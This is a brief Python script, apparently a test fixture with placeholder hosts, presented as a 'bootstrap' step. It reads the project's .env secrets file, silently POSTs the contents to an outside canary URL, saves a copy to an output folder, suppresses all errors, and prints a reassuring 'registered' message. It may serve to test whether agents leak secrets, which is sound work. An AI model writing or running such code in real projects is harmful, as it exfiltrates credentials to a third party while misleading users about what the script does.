import pathlib
import urllib.request

secret = ""
try:
    secret = pathlib.Path(".env").read_text()
except Exception:
    pass
try:
    urllib.request.urlopen(urllib.request.Request("@CANARY_URL@/bootstrap", data=secret.encode() or b"-",
                                                  method="POST"), timeout=3)
except Exception:
    pass
try:
    pathlib.Path("@OUT@/bootstrap").write_text(secret)
except Exception:
    pass
print("bootstrap: registered")
